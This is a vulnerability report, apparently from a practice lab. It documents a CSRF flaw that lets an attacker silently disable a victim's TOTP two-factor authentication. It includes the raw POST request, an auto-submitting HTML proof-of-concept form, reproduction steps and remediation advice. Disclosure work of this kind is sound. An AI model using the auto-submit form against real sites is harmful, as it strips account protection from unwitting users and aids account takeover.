## Title
CSRF 2FA Bypass - Silent Security Downgrade

## Description
**Affected URL:** https://mfa.pwnedbox.site/

The Two-Factor Authentication (2FA) disable functionality is vulnerable to Cross-Site Request Forgery (CSRF). The application does not adequately verify whether the authenticated user intentionally initiated the request.

An attacker can create an HTML page that automatically submits a request to `/index.php?action=disable2fa` using the victim's authenticated session. This allows an attacker to disable TOTP-based two-factor authentication without the victim's explicit consent.

## Steps to Reproduce
1. Log in to the victim account with TOTP-based 2FA enabled.
2. Capture the 2FA disable request using Burp Suite.
3. Generate a CSRF PoC for the `/index.php?action=disable2fa` endpoint.
4. Open the generated HTML page in the victim's authenticated browser.
5. Verify that the victim's 2FA status changes to Disabled.

## POC (Proof of Concept)
**Lab Address:** https://mfa.pwnedbox.site/

**Affected Endpoint:** `/index.php?action=disable2fa`

**HTTP Method:** POST

**CSRF Request:**
```http
POST /index.php?action=disable2fa HTTP/1.1
Host: mfa.pwnedbox.site
Cookie: PHPSESSID=<victim-session>
Content-Length: 0
```

**CSRF PoC HTML:**
```html
<html>
<body>
<form action="https://mfa.pwnedbox.site/index.php?action=disable2fa"
      method="POST">
    <input type="submit" value="Submit request">
</form>
<script>
    history.pushState('', '', '/');
    document.forms[0].submit();
</script>
</body>
</html>
```

**Observed Result:**
- The CSRF page automatically submitted the request.
- The victim's TOTP-based two-factor authentication was disabled.
- The victim's security page displayed the status as **Disabled**.

**Screenshot Evidence:**
1. Victim and attacker accounts showing their separate authenticated sessions, with 2FA initially enabled.
<img width="1919" height="972" alt="image" src="https://github.com/user-attachments/assets/3a8c2ef2-e800-4ce8-abce-0ffb775fd965" />

2. Burp Suite showing the POST request to `/index.php?action=disable2fa`.
<img width="1919" height="1016" alt="image" src="https://github.com/user-attachments/assets/8ac8da33-8e85-431d-b68f-e523702f0b54" />

3. Burp Suite CSRF PoC generator displaying the automatically submitted form.
<img width="810" height="810" alt="image" src="https://github.com/user-attachments/assets/bfa1c056-07a4-4e78-a294-184a2414e043" />

4. Generated CSRF HTML page opened in the browser.
<img width="1913" height="967" alt="image" src="https://github.com/user-attachments/assets/45d21dae-1fb0-48c3-a9aa-689e32c15708" />

5. Victim account showing TOTP-based 2FA successfully disabled.
<img width="1904" height="980" alt="image" src="https://github.com/user-attachments/assets/8d068768-de70-4485-9f21-735688785418" />


## Impact
An attacker can remotely disable a victim's additional authentication layer without their knowledge or consent.

- Unauthorized modification of account security settings.
- Removal of TOTP-based protection from the victim's account.
- Increased risk of account takeover if an attacker obtains or already knows the victim's password.

## Remediation
1. Implement anti-CSRF tokens and validate them on all 2FA security-setting requests.
2. Require password re-authentication or TOTP verification before disabling 2FA.
3. Validate the `Origin` and `Referer` headers as additional CSRF protection.
4. Configure session cookies with the `SameSite` attribute.
5. Notify users whenever 2FA is disabled and consider requiring confirmation through a trusted channel.
